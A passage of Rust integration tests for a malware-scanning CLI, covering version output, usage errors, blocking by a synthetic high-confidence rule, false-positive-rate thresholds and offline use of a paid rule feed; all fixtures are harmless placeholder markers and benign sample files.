    assert!(stderr.contains("general/"), "{stderr}");
    assert!(stderr.contains("SCAN_MODELS_DIR="), "{stderr}");
    assert!(!stderr.contains("update-rules"), "{stderr}");
}

#[test]
fn version_json_reports_the_build_and_rule_sources() {
    let fixture = Fixture::new();
    let output = fixture.smoke(&["version", "--format", "json"], 0);
    let value: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(value["version"], env!("CARGO_PKG_VERSION"));
    for key in ["models", "traits", "bloom"] {
        assert!(value.get(key).is_some(), "missing {key}: {value}");
    }
}

#[test]
fn required_operands_are_usage_errors() {
    let fixture = Fixture::new();
    for name in ["url", "purl", "render"] {
        let output = fixture.smoke(&[name], 2);
        assert!(String::from_utf8_lossy(&output.stderr).contains("required"));
    }
}

/// A hostile trait that states certainty blocks a small file with no model or
/// trait-floor agreement. One that states less does not, and neither does a
/// certain one in a file large enough for the model to read.
#[test]
fn a_certain_trait_blocks_a_small_file_alone() {
    let f = Fixture::new();
    let dir = f
        .traits
        .join("objectives/execution/automation/prompt-agent");
    fs::create_dir_all(&dir).unwrap();
    for (id, conf) in [("certain", "1.0"), ("confident", "0.99")] {
        fs::write(
            dir.join(format!("{id}-fixture.yaml")),
            format!(
                r"
defaults:
  platforms: [unix, windows]
  for: [text]
traits:
  - id: {id}
    desc: Synthetic model template marker
    crit: hostile
    conf: {conf}
    if: {{type: text, substr: atomscan-{id}-template}}
"
            ),
        )
        .unwrap();
    }
    for (id, padding, blocked) in [
        ("certain", 0, true),
        ("confident", 0, false),
        ("certain", 16 * 1024, false),
    ] {
        let template = f.root.path().join(format!("{id}-{padding}.txt"));
        let text =
            format!("{{%- if add_generation_prompt %}}atomscan-{id}-template{{%- endif %}}\n");
        fs::write(&template, text + &" ".repeat(padding)).unwrap();
        let mut cmd = f.command(&["--local", "-f", "json", template.to_str().unwrap()]);
        cmd.env("SCAN_LOCAL", "1")
            .env("SCAN_NO_ANALYSIS_CACHE", "1");
        // `run` asserts the exit status: 1 blocks, 0 allows.
        f.run(&mut cmd, i32::from(blocked), Duration::from_secs(60));
    }
}

#[test]
fn fpr_override_changes_compact_grade_but_not_the_full_analysis() {
    let _turn = platform_data_turn();
    let f = Fixture::new();
    // The stock smoke fixture always returns probability zero. Give this
    // disposable copy finite log-odds by changing its single leaf's weights.
    let model = f.models.join("general/model.onnx");
    let mut bytes = fs::read(&model).unwrap();
    let attribute = b"class_weights\xa0\x01\x06\x3a\x08";
    let at = bytes
        .windows(attribute.len())
        .position(|v| v == attribute)
        .unwrap()
        + attribute.len();
    bytes[at..at + 4].copy_from_slice(&0.5f32.to_le_bytes());
    bytes[at + 4..at + 8].copy_from_slice(&0.5f32.to_le_bytes());
    fs::write(model, bytes).unwrap();
    // The finite fixture score cannot reach the strict cut but will reach
    // the looser one. Neither cut depends on the caller's FPR.
    fs::write(
        f.models.join("config.json"),
        br#"{
        "cut_space":"logit", "default_severity_level":25, "levels":[
            {"level":25,"hostile":{"thresholds":{"general":100.0}}},
            {"level":1000,"hostile":{"thresholds":{"general":-100.0}}}
        ]
    }"#,
    )
    .unwrap();
    fs::write(
        f.traits.join("metadata/fpr-smoke.yaml"),
        r#"
defaults:
  platforms: [unix, windows]
  for: [javascript]
traits:
  - id: fpr-smoke-never
    desc: An intentionally absent test fixture marker
    crit: notable
    conf: 1.0
    if: {type: string_literal, exact: absent-fpr-smoke-marker}
"#,
    )
    .unwrap();
    let path = f.root.path().join("answer.js");
    fs::write(&path, "export const answer = 42;\n").unwrap();
    let path = path.to_str().unwrap();
    let compact = |budget, exit| {
        let output = f.smoke(
            &["--offline", "--fpr", budget, "-f", "json", "path", path],
            exit,
        );
        serde_json::from_slice::<serde_json::Value>(&output.stdout).unwrap()
    };
    let strict = compact("0", 0);
    let loose = compact("1000", 1);
    assert_eq!(strict["severity"], "benign", "{strict}");
    assert_eq!(loose["severity"], "hostile", "{loose}");
    assert_eq!(strict["fires_at"], 1000);
    assert_eq!(strict["fires_at"], loose["fires_at"]);
    assert_eq!(strict["cutoff"], 25);
    assert_eq!(strict["likelihood"], loose["likelihood"]);
    let full = |budget, exit| {
        let output = f.smoke(
            &[
                "--offline",
                "--fpr",
                budget,
                "-f",
                "json-full",
                "path",
                path,
            ],
            exit,
        );
        let mut lines: Vec<serde_json::Value> = String::from_utf8(output.stdout)
            .unwrap()
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        let stamp = lines[0]["scan"].as_object_mut().unwrap();
        assert_eq!(stamp["cutoff"], 25);
        assert!(!stamp.contains_key("effective_fpr"));
        stamp.remove("at");
        // Without an install manifest the ruleset is as new as the scan, so
        // its time is a wall clock too.
        stamp.remove("ruleset_at");
        lines
    };
    assert_eq!(full("0", 0), full("1000", 1));
}

/// `--no-update` with a paid feed (`SCAN_FEED=zero-day`) must not require
/// `SCAN_TOKEN` when that feed's rules are already installed (as in a pre-baked
/// container image), and must still fail cleanly when they are not installed.
#[cfg(any(target_os = "linux", target_os = "macos"))]
#[test]
fn paid_feed_with_no_update_uses_installed_rules_without_token() {
    let f = Fixture::new();
    let sample = f.root.path().join("clean.sh");
    fs::write(&sample, "#!/bin/sh\necho ok\n").unwrap();

    let run_zdf = |expected: i32| {
        let mut cmd = f.command(&["--follow=none", "path", sample.to_str().unwrap()]);
        // Remove CLEAVE_TRAITS_DIR so cleave resolves the named feed's own
        // installed directory, and leave SCAN_TOKEN unset.
        cmd.env_remove("CLEAVE_TRAITS_DIR")
            .env("SCAN_FEED", "zero-day");
        f.run(&mut cmd, expected, Duration::from_secs(60))
    };

    // Without installed rules, `--no-update` still refuses cleanly with the
    // subscription prompt instead of proceeding without rules.
    let missing = run_zdf(1);
    let stderr = String::from_utf8_lossy(&missing.stderr);
    assert!(
        stderr.contains("requires a subscription") || stderr.contains("SCAN_TOKEN"),
        "expected subscription error when rules are missing: {stderr}"
    );

    // Install rules into the zero-day feed directory; `--no-update` now scans
    // with no `SCAN_TOKEN` (matching `serve --no-update` and `--offline`).
    let data_root = f.root.path().join(if cfg!(target_os = "macos") {
        "Library/Application Support"
    } else {
        "data"
    });
    let zdf_dir = data_root.join("atomdrift/cleave/rules-zero-day");
    fs::create_dir_all(zdf_dir.join("metadata")).unwrap();
    fs::write(
        zdf_dir.join("metadata/smoke.yaml"),
        "traits:\n  - id: smoke-noop\n    desc: Smoke fixture\n    crit: inert\n    conf: 0.5\n    if: {type: text, exact: never-matches-smoke-xyz}\n",
    )
    .unwrap();

    run_zdf(0);
}
